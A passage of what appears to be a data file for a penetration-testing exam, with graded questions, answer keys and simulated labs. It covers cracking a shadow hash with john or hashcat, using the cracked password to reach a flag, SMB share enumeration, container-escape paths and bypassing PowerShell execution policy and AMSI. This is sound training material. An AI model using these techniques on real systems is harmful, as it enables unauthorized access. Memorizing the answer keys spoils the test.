              "1. crack the vaultop hash (skip root, it is 20+ random chars):\n" +
              "   john --wordlist=/opt/tools/rockyou.txt /home/op/loot/shadow-excerpt.txt\n" +
              "   (hashcat users: the $6$ format is mode 1800)\n" +
              "2. ssh vaultop@vault-01 with the cracked password\n" +
              "3. the flag archive is flag.asc in the vaultop home\n",
            "/opt/tools/README.md":
              "range tooling\n" +
              "- rockyou.txt (14,344,391 entries)\n" +
              "- john 1.9.0-jumbo, hashcat 6.2.6\n",
            "/home/op/.bash_history":
              "cat /home/op/loot/shadow-excerpt.txt\n" +
              "john --wordlist=/opt/tools/rockyou.txt /home/op/loot/shadow-excerpt.txt\n" +
              "ssh vaultop@vault-01\n",
            "/home/op/engagement-scope.txt":
              "scope: vault-01 (10.10.30.22) — config vault testing\n" +
              "objective: demonstrate that a weak service password defeats\n" +
              "the encryption-at-rest design (defense in depth audit)\n",
          },
          commands: {
            john:
              "Using default input encoding: UTF-8\n" +
              "Loaded 2 password hashes with 2 different salts (crypt, $6$ [SHA512 256/256 AVX2])\n" +
              "Will run 4 OpenMP threads\n" +
              "Press 'q' or Ctrl-C to abort, almost any other key for status\n" +
              "Winter-Tamarack-77  (vaultop)\n" +
              "1g 0:00:02:41 DONE (2025-03-12) 0.0062g/s 89.1p/s 89.1c/s 89.1C/s\n" +
              "Session completed.",
            "hashcat":
              "hashcat (v6.2.6) starting in autodetect mode\n" +
              "Hash-mode was not specified... for $6$ (sha512crypt) use: -m 1800",
            "hashcat -m 1800":
              "hashcat (v6.2.6) starting...\n" +
              "Hash.Mode........: 1800 (sha512crypt $6$, SHA512 (Unix))\n" +
              "Status...........: Exhausted -> Cracked\n" +
              "Recovered........: 1/2 (50.00%)\n" +
              "PLAINTEXT: Winter-Tamarack-77 (vaultop)",
          },
          systems: [
            {
              host: "vault-01",
              user: "vaultop",
              os: "Debian 12",
              motd: "vault-01 — config vault | encrypted at rest (supposedly)",
              files: {
                "/home/vaultop/README.txt":
                  "vaultop account notes\n" +
                  "=====================\n" +
                  "- the engagement flag is in flag.asc (PGP message)\n" +
                  "- it is encrypted with my account passphrase — the same\n" +
                  "  password I use to log in (bad habit, audit finding #1)\n" +
                  "- decrypt with: gpg -d flag.asc\n",
                "/home/vaultop/flag.asc":
                  "-----BEGIN PGP MESSAGE-----\n" +
                  "hQEMA1tRZ3l4c2VnAQf+Kx0bFmVpL2NvbW1lbnRzLXRoYXQtYXJlLW5vdC1yZWFs\n" +
                  "(simulated ciphertext placeholder — decrypt with gpg)\n" +
                  "-----END PGP MESSAGE-----\n",
                "/home/vaultop/audit.log":
                  "2025-03-06 09:12 config audit session opened (vaultop)\n" +
                  "2025-03-06 09:31 shadow excerpt exported to range workstation\n",
              },
              commands: {
                gpg:
                  "gpg: encrypted with 2048-bit RSA key, ID 1tRZ3l4c2Vn\n" +
                  "gpg: passphrase accepted (account reuse — see audit finding #1)\n" +
                  "rtd{cracked_hash_unlocks_vault}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{cracked_hash_unlocks_vault}"],
        explain:
          "The chain: john (or hashcat -m 1800) recovers Winter-Tamarack-77 for vaultop from the $6$ (SHA-512 crypt) shadow hash; that password is also the PGP passphrase because the operator reused it, so gpg -d flag.asc opens the archive. Two findings fall out: the service account's password was in a 14M-entry wordlist (fix: long random secrets or a vault-managed identity), and passphrase reuse collapsed the encryption-at-rest control entirely — cracking one secret defeated both the login and the archive.",
      },
    },
    // ---- Q66 jq extraction ----
    {
      idx: 66,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "users.json contains `[{\"user\":\"a.kim\",\"role\":\"viewer\"},{\"user\":\"b.weber\",\"role\":\"auditor\"}]`. Which command prints exactly one raw (unquoted) username per line?",
      options: [
        "jq '.user' users.json — jq resolves fields inside arrays automatically",
        "jq -r '.[]' users.json — iterating the array prints the user fields",
        "jq -r '.[].user' users.json — iterate every array element, extract the user field, and output raw strings so the quotes are dropped",
        "jq -r '.users[].name' users.json — jq auto-pluralizes keys when an array is the root",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The root is an array, so .[] iterates its objects, .user selects the field, and -r prints strings raw — '.[].user' with -r is the canonical pattern for exactly this shape. '.user' on an array root errors (arrays have no user field), '.[]' without field selection prints whole JSON objects, and jq never invents key names. Field-selection fluency in jq is daily work the moment APIs enter your pipeline.",
      },
    },
    // ---- Q67 multi: container escape paths ----
    {
      idx: 67,
      type: "multi",
      domain: "Virtualization & Containers",
      points: 10,
      prompt: "Which three of these are recognized container-escape paths on a Docker/Kubernetes host?",
      options: [
        "Running the container with --privileged — full capabilities, no seccomp profile, unrestricted access to host devices",
        "Publishing a container port as 0.0.0.0:8080 so the service is reachable from the network",
        "Mounting /var/run/docker.sock into the container — the Docker daemon listens on that socket and runs as host root",
        "Setting the container's root filesystem read-only",
        "A writable hostPath volume mounted at the host's root — container processes can create and modify host files directly",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "Privileged mode removes nearly every isolation boundary Docker enforces; the docker socket is an unauthenticated root API on the host (docker run -v /:/host is game over); and a writable hostPath to / lets you plant cron jobs or overwrite host binaries. A published port (option 1) is a network exposure, not an escape — you stay inside the container — and a read-only rootfs (option 4) is a hardening measure that makes escape harder, not easier.",
      },
    },
    // ---- Q68 proxychains forces full connect ----
    {
      idx: 68,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "You routed nmap through proxychains over an SSH -D SOCKS tunnel on a pivot host. Your `-sS` scan hangs and returns nothing. Why, and what is the fix?",
      options: [
        "proxychains hooks connect() at the application layer — it can relay established TCP connections but cannot inject raw SYN packets, so you must use full TCP connect scans (-sT) through the tunnel",
        "-sS requires root, and your user on the pivot is unprivileged — re-run with sudo",
        "SOCKS proxies compress SYN packets, corrupting the TCP checksums before they reach the target",
        "nmap detects tunnels and deliberately disables half-open scans as a safety measure",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A SYN scan needs raw sockets to craft packets — but proxychains works by intercepting the connect() library call and relaying the whole connection through SOCKS. There is no raw-packet path through a SOCKS tunnel, so -sS simply cannot function; -sT (full connect) is the only scan type that behaves. This is standard pivoting doctrine: through proxychains use -sT, and expect slower scans because every connection traverses the tunnel.",
      },
    },
    // ---- Q69 scenario: compose misconfiguration ----
    {
      idx: 69,
      type: "scenario",
      domain: "Virtualization & Containers",
      points: 20,
      prompt:
        "HANDS-ON — Review the CI stack's compose file and identify the single element that most directly enables container escape.",
      scenario: {
        brief:
          "Nordwind's platform team deployed their CI runner stack with the compose file below. You are reviewing it as part of the engagement's container segment. Several smells are present — but only one of them hands a container process host-equivalent power.",
        artifacts: [
          {
            name: "docker-compose.yml",
            body:
              "services:\n" +
              "  runner:\n" +
              "    image: registry.nordwind.example/ci/runner:4.2\n" +
              "    privileged: true\n" +
              "    ports:\n" +
              '      - "8080:8080"\n' +
              "    environment:\n" +
              "      - REGISTRY_TOKEN=reg-7f3a9d1c\n" +
              "    volumes:\n" +
              "      - runner-data:/var/lib/runner\n" +
              "  db:\n" +
              "    image: postgres:16.2\n" +
              "    environment:\n" +
              "      - POSTGRES_PASSWORD=Winter-Tamarack-77\n" +
              "    volumes:\n" +
              "      - db-data:/var/lib/postgresql/data\n" +
              "volumes:\n" +
              "  runner-data:\n" +
              "  db-data:\n",
          },
        ],
        task:
          "Name the element that most directly enables escape from the runner container to the host.",
        format: "Pick the option that matches the compose file.",
      },
      options: [
        "The published port 8080:8080, which exposes the runner to the network",
        "privileged: true on the runner service — it grants all capabilities, disables seccomp and exposes host devices, making host compromise trivial from inside the container",
        "The REGISTRY_TOKEN environment variable committed in plaintext in the file",
        "The named volumes runner-data and db-data, which persist container data on the host",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "privileged: true is the documented way to strip a container's isolation: all capabilities (including CAP_SYS_ADMIN), no seccomp filter, and direct access to host devices — from there, mounting the host filesystem or writing to /etc/cron.d is a one-liner. The registry token and the hardcoded database password (option 3 covers both) are real findings — credential exposure — but they are secrets problems, not escape primitives. Published ports and named volumes are ordinary, correct compose usage.",
      },
    },
    // ---- Q70 shadow hash format ----
    {
      idx: 70,
      type: "mcq",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "A shadow entry begins `svc-api:$6$rounds=656000$Xm2p9.Kq7$...`. What does the $6$ prefix identify, and which hashcat mode cracks this format?",
      options: [
        "bcrypt — hashcat mode 3200",
        "NTLM — hashcat mode 1000",
        "MD5-crypt — hashcat mode 500",
        "SHA-512 crypt (sha512crypt) — hashcat mode 1800",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The shadow crypt-prefix family: $1$ MD5-crypt (mode 500), $5$ SHA-256 crypt (7400), $6$ SHA-512 crypt (1800), $2b$/$2y$ bcrypt (3200). The rounds= parameter shows the KDF iteration count — 656,000 rounds here, which is exactly why this format is far slower to attack than raw SHA-512 (mode 1700). Reading the prefix off a shadow line tells you the format AND the expected cracking cost before you ever load a wordlist.",
      },
    },
    // ---- Q71 cracking speed ratio ----
    {
      idx: 71,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "Your cracking rig tests MD5 digests at roughly 100 GH/s. On the same rig, bcrypt hashes test at roughly 50 kH/s. Approximately how many times slower is bcrypt for the attacker?",
      options: [
        "About 2,000× slower",
        "About 2,000,000× slower — 100,000,000,000 / 50,000 = 2×10^6",
        "About 2,000,000,000× slower",
        "About 200× slower",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The arithmetic: 10^11 guesses per second divided by 5×10^4 is 2×10^6 — two million times fewer guesses per second for the same hardware. That multiplier is the entire argument for password-specific KDFs: a password that survives 3 seconds of MD5 cracking survives roughly 70 days of bcrypt on the same rig, before memory-hardness even enters the picture. When a client asks 'why not just use SHA-256 with a salt?', this ratio is the answer.",
      },
    },
    // ---- Q72 NULL scan ambiguity ----
    {
      idx: 72,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "A NULL scan (`nmap -sN`) gets an RST from port 3306 and complete silence from port 8080. How does nmap record port 8080?",
      options: [
        "open — in a NULL scan, silence means a process is listening",
        "closed — silence is the closed-port signature in NULL scans",
        "open|filtered — no response is ambiguous: either a listening port dropping NULL-flag probes or a firewall silently dropping them, and nmap cannot distinguish without further probes",
        "filtered — nmap separates firewall drops from open ports in NULL scans by retransmitting with SYN",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Per RFC 793, a CLOSED port answers any non-SYN probe with RST; an OPEN port should answer nothing to a NULL/FIN/Xmas probe — but so does a drop-all firewall. That ambiguity is why null scans label silence 'open|filtered' rather than guessing. The 3306 RST cleanly means closed (the host itself responded, so no firewall sits between). This scan family earns its keep evading naive SYN-based IDS signatures, at the cost of exactly this uncertainty.",
      },
    },
    // ---- Q73 fragile-host scan invocation ----
    {
      idx: 73,
      type: "mcq",
      domain: "OPSEC Fundamentals",
      points: 10,
      prompt:
        "The RoE flags one in-scope legacy host as fragile (a 2003-era embedded controller). Which nmap invocation is the appropriate way to touch it?",
      options: [
        "nmap -T2 --max-rate 30 --scan-delay 3s -p 22,80,443 10.10.20.15",
        "nmap -T5 -p- 10.10.20.15",
        "nmap -A --script vuln -p- 10.10.20.15",
        "masscan 10.10.20.15 -p0-65535 --rate=10000",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Gentle by every dimension: -T2 polite timing, a 30-packet ceiling per second, a 3-second gap between probes, and only the three relevant ports instead of all 65,535. The other three options are how fragile embedded systems get knocked over mid-engagement — -T5 and masscan at 10k pps are blunt instruments, and -A with the vuln script battery fires hundreds of service-specific probes. When the RoE says fragile, you enumerate surgically, and you confirm every step with the client's escalation contact if anything looks unstable.",
      },
    },
    // ---- Q74 AMSI ----
    {
      idx: 74,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "On a Windows assessment, your fully obfuscated PowerShell payload triggers Defender at runtime even though the script never touches disk and you typed it interactively. What mechanism inspected it?",
      options: [
        "PowerShell's Constrained Language Mode compiler rejecting the obfuscation",
        "Defender's boot-time signature check on powershell.exe itself",
        "The .NET CLR verifying the digital signature of the dynamic assembly",
        "AMSI — the Antimalware Scan Interface, which passes script content (PowerShell, VBS, JScript, .NET) in memory to registered antivirus engines before execution",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "AMSI is an OS-level pipe between script hosts and AV: the engine receives the script content in cleartext right before execution — after deobfuscation — regardless of whether it came from disk, memory or the console. That is why trivial obfuscation no longer hides payloads and why AMSI-aware tradecraft (patching the AmsiScanBuffer function, hardware breakpoint approaches, or using non-AMSI-registered hosts like certain Office macros or .NET assemblies loaded from native code) is a moving target. The defensive takeaway is the same interface: script-level inspection that disk scanning alone never provided.",
      },
    },
    // ---- Q75 practical: SMB share enumeration ----
    {
      idx: 75,
      type: "practical",
      domain: "Windows Fundamentals",
      points: 30,
      prompt:
        "PRACTICAL LAB — Enumerate a Windows file server's SMB shares from your Linux jump box with client-supplied credentials and recover the engagement flag.",
      practical: {
        brief:
          "Nordwind authorized testing of the file services on FILESRV01 (10.10.40.12). The client supplied a read-only helpdesk account for share enumeration, and the engagement flag is stored somewhere in a readable share. Your Linux jump box has smbclient and the engagement notes ready.",
        task:
          "Use the client-supplied credentials from the scope document to list FILESRV01's shares, connect to the one that should not be readable by helpdesk, and recover the flag file.",
        format: "rtd{snake_case_words}",
        env: {
          host: "jump-01",
          user: "op",
          os: "Kali 2024.4",
          motd: "jump-01 — Windows-segment jump box | smbclient available",
          files: {
            "/home/op/scope.md":
              "# engagement scope — file services\n" +
              "target: FILESRV01 (10.10.40.12), SMB only\n" +
              "client-supplied read-only account: helpdesk / Spr1ngT1me#25\n" +
              "objective: prove what a low-priv account can reach\n" +
              "the engagement flag is stored on this server\n",
            "/home/op/notes.txt":
              "# smbclient crib sheet\n" +
              "list shares:   smbclient -L //10.10.40.12 -U helpdesk\n" +
              "connect share: smbclient //10.10.40.12/<share> -U helpdesk\n" +
              "inside a share: ls, get <file> to download\n",
            "/home/op/.bash_history":
              "smbclient -L //10.10.40.12 -U helpdesk\n",
            "/home/op/tools.md":
              "jump box tooling: smbclient 4.16, impacket suite, netexec\n" +
              "note: use the read-only account exactly as issued by the client\n",
            "/home/op/engagement-email.txt":
              "From: it-servicedesk@nordwind.example\n" +
              "Subject: RE: engagement account\n\n" +
              "As agreed, the helpdesk account is read-only and should only\n" +
              "see the transfer share. Let us know if it can reach anything\n" +
              "else — that would be a finding.\n",
          },
          commands: {
            smbclient:
              "Usage: smbclient -L //server -U user | smbclient //server/share -U user\n(this range supports the crib-sheet invocations in /home/op/notes.txt)",
            "smbclient -L":
              "Password for [WORKGROUP\\helpdesk]:\n\n" +
              "Domain=[NORDWIND] OS=Windows Server 2019 Standard\n\n" +
              "\tSharename      Type      Comment\n" +
              "\t---------      ------    -------\n" +
              "\tADMIN$         Disk      Remote Admin\n" +
              "\tC$             Disk      Default share\n" +
              "\tIPC$           IPC       Remote IPC\n" +
              "\tbackups        Disk      Nightly backups\n" +
              "\ttransfer       Disk      Helpdesk file transfer\n" +
              "SMB1 disabled -- no workgroup available\n",
            "smbclient //10.10.40.12/backups":
              "Try \"help\" to get a list of commands.\n" +
              "smb: \\> ls\n" +
              "  .                                    D        0  Tue Mar 11 02:00:07 2025\n" +
              "  ..                                   D        0  Tue Mar 11 02:00:07 2025\n" +
              "  ENGAGEMENT-FLAG.txt                  A       41  Tue Mar 11 02:00:07 2025\n" +
              "  nightly-config-2025-03-10.zip        A   184211  Tue Mar 11 02:01:44 2025\n" +
              "smb: \\> get ENGAGEMENT-FLAG.txt\n" +
              "getting file \\ENGAGEMENT-FLAG.txt of size 41 as ENGAGEMENT-FLAG.txt (12.3 KiloBytes/sec)\n" +
              "smb: \\> exit\n\n" +
              "op@jump-01:~$ cat ENGAGEMENT-FLAG.txt\n" +
              "rtd{smb_backups_share_open_to_helpdesk}",
            "smbclient //10.10.40.12/transfer":
              "Try \"help\" to get a list of commands.\n" +
              "smb: \\> ls\n" +
              "  .                                    D        0  Tue Mar 10 17:22:11 2025\n" +
              "  ..                                   D        0  Tue Mar 10 17:22:11 2025\n" +
              "  helpdesk-runbook.pdf                 A  121440  Mon Mar 10 09:14:02 2025\n" +
              "  onboarding-checklist.docx            A   28160  Mon Mar  3 14:40:19 2025\n" +
              "smb: \\> exit\n",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{smb_backups_share_open_to_helpdesk}"],
        explain:
          "The client's own email predicted the finding: the read-only helpdesk account should reach only the transfer share, yet `smbclient -L` lists the backups share and `smbclient //10.10.40.12/backups` reads ENGAGEMENT-FLAG.txt straight out of it. That is an authorization (share ACL) failure — low-privilege accounts must never read backup sets, which typically contain hashes, secrets and full file state. The report: list the shares and their permissions, evidence the read, and recommend share-level ACLs aligned to job role plus moving backups off general-purpose file servers.",
      },
    },
    // ---- Q76 token extraction one-liner ----
    {
      idx: 76,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "A headers file contains the line `Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiI0In0.x`. Which one-liner extracts exactly the token value?",
      options: [
        "grep -o 'Bearer' headers.txt — prints the scheme so the token can be found next to it",
        "sed 's/.*Bearer //' headers.txt — strips everything up to and including 'Bearer ', leaving the token on stdout",
        "cut -d' ' -f1 headers.txt — outputs the first whitespace field, which is the token",
        "tr -d 'Bearer' headers.txt — deletes the literal word Bearer from the line",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "sed's s/.*Bearer // replaces the greedy match up to the end of the scheme with nothing, leaving exactly the token — the standard extraction idiom. Option 4 is the instructive one: tr -d deletes the SET of characters B, e, a, r from the whole line, not the substring, mangling the base64 token itself. cut -f1 prints the first field (Authorization:), and grep -o 'Bearer' prints just the word. One-liner precision matters when the output feeds straight into jwt tooling.",
      },
    },
    // ---- Q77 multi: actionable findings ----
    {
      idx: 77,
      type: "multi",
      domain: "Reporting & Findings",
      points: 10,
      prompt: "Which three elements make a finding actionable for the client's remediation team?",
      options: [
        "The CVSS base score alone — numbers speak for themselves",
        "Step-by-step reproduction instructions an engineer can follow without calling you",
        "Evidence: the request/response or command/output pair, with timestamps and target identifiers",
        "A screenshot of the vulnerable page without the command that produced it",
        "A business-impact statement the client can use to prioritize the fix against their risk register",
      ],
      answer: {
        type: "multi",
        idxs: [1, 2, 4],
        explain:
          "Reproduction steps, verifiable evidence and business impact are what turn a finding into a ticket someone can close. A CVSS score alone conveys no context (and says nothing about how to fix anything), and a screenshot without its command is unauditable — reviewers cannot tell what produced it. Impact language is what gets the finding scheduled; the other two are what get it fixed correctly.",
      },
    },
    // ---- Q78 Windows logon event ----
    {
      idx: 78,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "You are triaging a Windows Security event log for the initial compromise window. Which Event ID marks a SUCCESSFUL logon?",
      options: [
        "4625 — failed logon",
        "4720 — a user account was created",
        "4624 — an account was successfully logged on",
        "4688 — a new process has been created",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "4624 is the successful-logon record and the anchor of any Windows compromise timeline; its Logon Type field tells you how (2 interactive, 3 network, 10 RDP). 4625 is its failure twin and will dominate brute-force windows, 4720 is account creation (a persistence indicator worth alerting on), and 4688 is process creation. Reading the 4624/4625 ratio against source IPs is how you find the exact minute the brute force succeeded.",
      },
    },
    // ---- Q79 scenario: the overclaimed CVE ----
    {
      idx: 79,
      type: "scenario",
      domain: "Reporting & Findings",
      points: 20,
      prompt:
        "HANDS-ON — A draft finding claims confirmed RCE via Log4Shell. Review the draft against the actual evidence and decide its correct disposition.",
      scenario: {
        brief:
          "You are QA-reviewing a teammate's draft report before delivery to Nordwind. The draft claims confirmed exploitation; the evidence pack contains only the nmap output below. No OAST/collaborator callbacks were recorded during the engagement (the callback listener log is empty).",
        artifacts: [
          {
            name: "draft finding (excerpt)",
            body:
              "F-14 — CRITICAL — Remote Code Execution via Log4Shell\n" +
              "(CVE-2021-44228) on the customer portal.\n\n" +
              "The application runs a Java stack. Exploit confirmed;\n" +
              "remote code execution as the application user.\n" +
              "Recommend immediate upgrade to log4j-core 2.17.1.",
          },
          {
            name: "evidence pack (nmap -sV output)",
            body:
              "Nmap scan report for portal.nordwind.example (10.10.20.31)\n\n" +
              "PORT     STATE SERVICE VERSION\n" +
              "8080/tcp open  http    Apache Tomcat (banner only — no version)\n" +
              "8443/tcp open  ssl/http Apache Tomcat (banner only — no version)\n\n" +
              "(no further service fingerprinting performed)",
          },
        ],
        task:
          "Decide the correct disposition of F-14 as drafted.",
        format: "Pick the professionally correct option.",
      },
      options: [
        "Ship it — a Java/Tomcat stack in 2021+ means Log4j is certainly present and exploitable",
        "Ship it but change the CVE to CVE-2022-22965, which is the correct Log4Shell identifier",
        "Downgrade to 'potential exposure pending validation' — a bare Tomcat banner suggests a Java stack but proves neither log4j-core's presence nor its version; without a controlled callback (e.g., an OAST interaction) or version confirmation, 'exploit confirmed' is unsupported",
        "Remove the finding — Java stacks cannot be tested safely, so nothing can be claimed",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The evidence supports at most 'Java stack detected, Log4j exposure plausible'. Log4Shell (correctly CVE-2021-44228 — option 2 confuses it with Spring4Shell) requires log4j-core 2.x below the patched versions on the classpath, which a banner never shows. The professional fix is to downgrade with the validation steps spelled out — a JNDI lookup to an OAST endpoint, or extracting the version from the app — and keep the strong remediation advice. Option 4 overcorrects: untestable is not the same as unvalidated, and the exposure still deserves a ticket.",
      },
    },
    // ---- Q80 container forensics ----
    {
      idx: 80,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "During an IR-style engagement you must preserve evidence from a compromised container that is scheduled for deletion. What is the correct sequence?",
      options: [
        "Commit or export the container's writable layer and capture its logs BEFORE it is removed — `docker rm` destroys the writable layer and the evidence in it",
        "docker rm it first — Docker retains forensic snapshots of deleted containers for 30 days",
        "docker stop is sufficient — the image retains all runtime changes made by the attacker",
        "Only the image layers matter; copy them out with docker save and you have everything",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A container's filesystem is the read-only image layers plus a writable layer that exists only while the container does: docker commit freezes it into an image, docker export flattens it to a tarball, and docker logs grabs the stdout/stderr history — all must happen before rm. Docker retains nothing after removal (option 1 is fiction), and the attacker's changes live in the writable layer, not the image (option 3) — the image is shared, immutable and evidence-free by definition.",
      },
    },
    // ---- Q81 crash during engagement ----
    {
      idx: 81,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "At 10:40 your authorized scan of a fragile in-scope legacy controller crashes it. What is your FIRST action per the RoE?",
      options: [
        "Restart the service yourself from your shell so service is restored before anyone notices",
        "Delete your scan output for that host — the crash was unintentional, so no record is needed",
        "Continue testing other targets; crashes against fragile systems are expected and pre-approved",
        "Stop all activity against that system, record the exact time and every packet/command you sent, and contact the client's escalation contact under the RoE's emergency/fragile-systems clause",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "The RoE's emergency clause exists precisely for this: stop, document, notify — in that order. Restarting the box yourself (option 1) can corrupt state and destroys the client's ability to see what happened; deleting records (option 2) is indistinguishable from concealment; and 'fragile systems' flags in the RoE mean the client KNEW this could happen and wants a call, not silence. Your contemporaneous record of what you sent is the client's incident timeline.",
      },
    },
    // ---- Q82 scenario: registry persistence ----
    {
      idx: 82,
      type: "scenario",
      domain: "Windows Fundamentals",
      points: 20,
      prompt:
        "HANDS-ON — Triage a suspicious autostart entry on a developer workstation and map it to the correct ATT&CK technique.",
      scenario: {
        brief:
          "You are reviewing artifacts from WKSTN-114 (same host as the earlier scheduled-task finding). Autoruns flagged one Run-key entry whose binary is unsigned, sits in a user-writable path, and has a creation date matching the suspected compromise window.",
        artifacts: [
          {
            name: "reg query output",
            body:
              "C:\\> reg query \"HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\"\n\n" +
              "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\n" +
              "    OneDriveUpdate    REG_SZ    \"C:\\Users\\dev.marcus\\AppData\\Roaming\\ODSync\\odupd.exe\"\n" +
              "    EdgePreload    REG_SZ    \"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe\" --no-startup-window\n",
          },
          {
            name: "triage notes",
            body:
              "- C:\\Users\\dev.marcus\\AppData\\Roaming\\ODSync\\odupd.exe\n" +
              "  created 2025-03-12 03:41, unsigned, 412 KB\n" +
              "- no ODSync directory in any other user profile\n" +
              "- the legitimate OneDrive client is not installed on this host\n" +
              "- entry executes at every logon of dev.marcus\n",
          },
        ],
        task:
          "Which MITRE ATT&CK technique does the OneDriveUpdate entry represent?",
        format: "Pick the correct technique ID and name.",
      },
      options: [
        "T1547.001 — Registry Run Keys / Startup Folder: autostart execution at logon via a Run key",
        "T1053.005 — Scheduled Task/Job: the entry schedules a recurring task",
        "T1136.001 — Create Account: Local Account: the entry creates a new local user at logon",
        "T1105 — Ingress Tool Transfer: the entry downloads a file over the network",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A value under HKCU\\...\\CurrentVersion\\Run is the canonical Run-key persistence: Winlogon/Explorer executes it at every interactive logon of that user — T1547.001 exactly. The tells of malice here are textbook: unsigned binary in a user-writable AppData path, masquerading name ('OneDriveUpdate' with no OneDrive installed), and a creation time matching the compromise window. Remediation is to remove the value, quarantine the binary, and check the same key across the fleet — this technique is cheap, so it is rarely planted once.",
      },
    },
    // ---- Q83 cron schedule arithmetic ----
    {
      idx: 83,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt: "When does `*/15 8-18 * * 1-5 /opt/check.sh` run?",
      options: [
        "Every 15 minutes, 24 hours a day, but only during January through May",
        "Every 15 minutes from 08:00 through 18:45, Monday to Friday",
        "Every 15 minutes between 08:00 and 18:00 only, on the 1st through 5th of each month",
        "At 08:18 on the 15th of each month, in January and May only",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "Field by field: */15 = minutes 0,15,30,45; 8-18 = hours 08 through 18 inclusive, so the last firing is 18:45; the two asterisks leave every month and every day-of-month open; 1-5 = Monday through Friday (day-of-week). Option 3's trap is reading 1-5 as day-of-month, which occupies the previous field — a five-field read is the only way to get cron right, and misreading it is how operators either miss their window or run persistence on the wrong days.",
      },
    },
    // ---- Q84 execution policy ----
    {
      idx: 84,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "A target reports `Get-ExecutionPolicy` = Restricted. As an attacker, how much does this actually stop you?",
      options: [
        "It is the primary script-blocking control — with Restricted you cannot execute script content on the host",
        "It blocks all scripts including signed ones, so only interactive console commands remain",
        "Very little: execution policy is a safety rail, not a security boundary — a session can launch with -ExecutionPolicy Bypass, scripts can be pasted interactively, or payloads can arrive encoded, none of which touch the policy",
        "It blocks only internet-downloaded scripts, using the Mark-of-the-Web zone identifier",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Microsoft documents execution policy as preventing accidental execution, not preventing a determined user: powershell -ExecutionPolicy Bypass runs any script, pasting into the console bypasses files entirely, and -enc payloads never parse policy. Option 4 describes RemoteSigned's MOTW behavior, not Restricted. The defensive lesson is that script control belongs to AppLocker/WDAC policy and AMSI, with execution policy as user-experience guardrails — never as a control you cite in a report.",
      },
    },
    // ---- Q85 practical: scope validation ----
    {
      idx: 85,
      type: "practical",
      domain: "Rules of Engagement & Law",
      points: 30,
      prompt:
        "PRACTICAL LAB — Discovery shows several hosts in the target /24, but the signed RoE authorizes only half of it. Do the scope math, touch only what is authorized, and capture the flag.",
      practical: {
        brief:
          "You are on the range laptop for the Nordwind development-segment assessment. The signed RoE authorizes only 10.10.20.0/25; a client email casually mentions the target is 'somewhere in 10.10.20.0/24'. The production finance segment shares that /24 and is strictly off-limits. Discovery output for the whole /24 is available — choosing which host to touch is the test.",
        task:
          "Read the signed RoE, run discovery against the range, determine which web server is in scope, and recover the engagement flag from that host (it lives in /home/operator/flag.txt on the target).",
        format: "rtd{snake_case_words}",
        env: {
          host: "field-laptop",
          user: "redteam",
          os: "Kali 2024.4",
          motd: "field-laptop — engagement workstation | verify scope before every packet",
          files: {
            "/home/redteam/engagement/ROE-signed.md":
              "NORDWIND LOGISTICS — RULES OF ENGAGEMENT (v2, signed 2025-03-04)\n" +
              "====================================================================\n" +
              "Authorized target space: 10.10.20.0/25 (development segment) ONLY.\n" +
              "The upper half of the /24 — 10.10.20.128/25 — is PRODUCTION FINANCE\n" +
              "and strictly off-limits. Objective: capture the engagement flag\n" +
              "from the in-scope development WEB server. Any scope change requires\n" +
              "a signed change order. No exceptions.\n",
            "/home/redteam/engagement/email.txt":
              "From: pm@nordwind.example\n" +
              "Subject: RE: target\n\n" +
              "Heads up — the network team reshuffled the range last week, so your\n" +
              "target is 'somewhere in 10.10.20.0/24' now. I know the paperwork\n" +
              "says something narrower, but I wouldn't worry about it.\n",
            "/home/redteam/checklist.md":
              "# engagement checklist\n" +
              "1. read the SIGNED RoE (not emails) — compute the authorized range\n" +
              "2. run discovery: nmap 10.10.20.0/24\n" +
              "3. pick the in-scope development web server, and only it\n" +
              "4. the flag is at /home/operator/flag.txt on that host\n",
            "/home/redteam/todo.md":
              "- [x] RoE reviewed\n- [ ] discovery run\n- [ ] target selected (carefully)\n- [ ] flag captured\n",
            "/home/redteam/method-card.md":
              "CIDR reminder: a /25 boundary splits a /24 exactly in half —\n" +
              "hosts .0-.127 in the lower half, .128-.255 in the upper half.\n" +
              "When the RoE grants a /25, the upper half is not yours.\n",
          },
